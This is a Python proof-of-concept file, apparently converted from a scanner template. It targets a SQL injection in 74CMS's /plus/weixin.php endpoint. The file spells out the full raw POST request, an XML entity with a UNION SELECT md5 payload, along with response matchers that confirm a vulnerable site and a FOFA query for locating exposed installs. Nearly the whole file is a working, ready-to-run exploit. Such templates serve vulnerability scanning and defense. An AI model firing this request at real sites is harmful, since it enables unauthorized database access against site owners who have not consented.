# -*- coding: utf-8 -*-
# POC: 74CMS weixin.php - SQL Injection  [severity: high]
# 源文件: 74cms-weixin-sqli.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '74cms-weixin-sqli',
 'info': {'name': '74CMS weixin.php - SQL Injection',
          'author': 'SleepingBag945',
          'severity': 'high',
          'description': 'There is a libxml_disable_entity_loader function to prevent XML eXternal '
                         'Entity Injection, but this function needs to be customized by the user. '
                         'If the user does not customize it, there will be no filtering, which '
                         'leads to SQL injection vulnerabilities.\n',
          'reference': ['https://cn-sec.com/archives/25900.html'],
          'metadata': {'verified': True, 'max-request': 1, 'fofa-query': 'app="骑士-74CMS"'},
          'tags': '74cms,weixin,sqli'},
 'variables': {'num': '999999999'},
 'http': [{'raw': ['POST '
                   '/plus/weixin.php?signature=da39a3ee5e6b4b0d3255bfef95601890afd80709&timestamp=&nonce= '
                   'HTTP/1.1\n'
                   'Host: {{Hostname}}\n'
                   'Content-Type: text/xml\n'
                   '\n'
                   '<?xml version="1.0" encoding="utf-8"?><!DOCTYPE copyright [<!ENTITY test '
                   'SYSTEM '
                   '"file:///">]><xml><ToUserName>&test;</ToUserName><FromUserName>1111</FromUserName><MsgType>123</MsgType><FuncFlag>3</FuncFlag><Content>1%\' '
                   'union select md5({{num}})#</Content></xml>\n'],
           'matchers-condition': 'and',
           'matchers': [{'type': 'word', 'part': 'body', 'words': ['{{md5(num)}}']},
                        {'type': 'status', 'status': [200]}]}]}
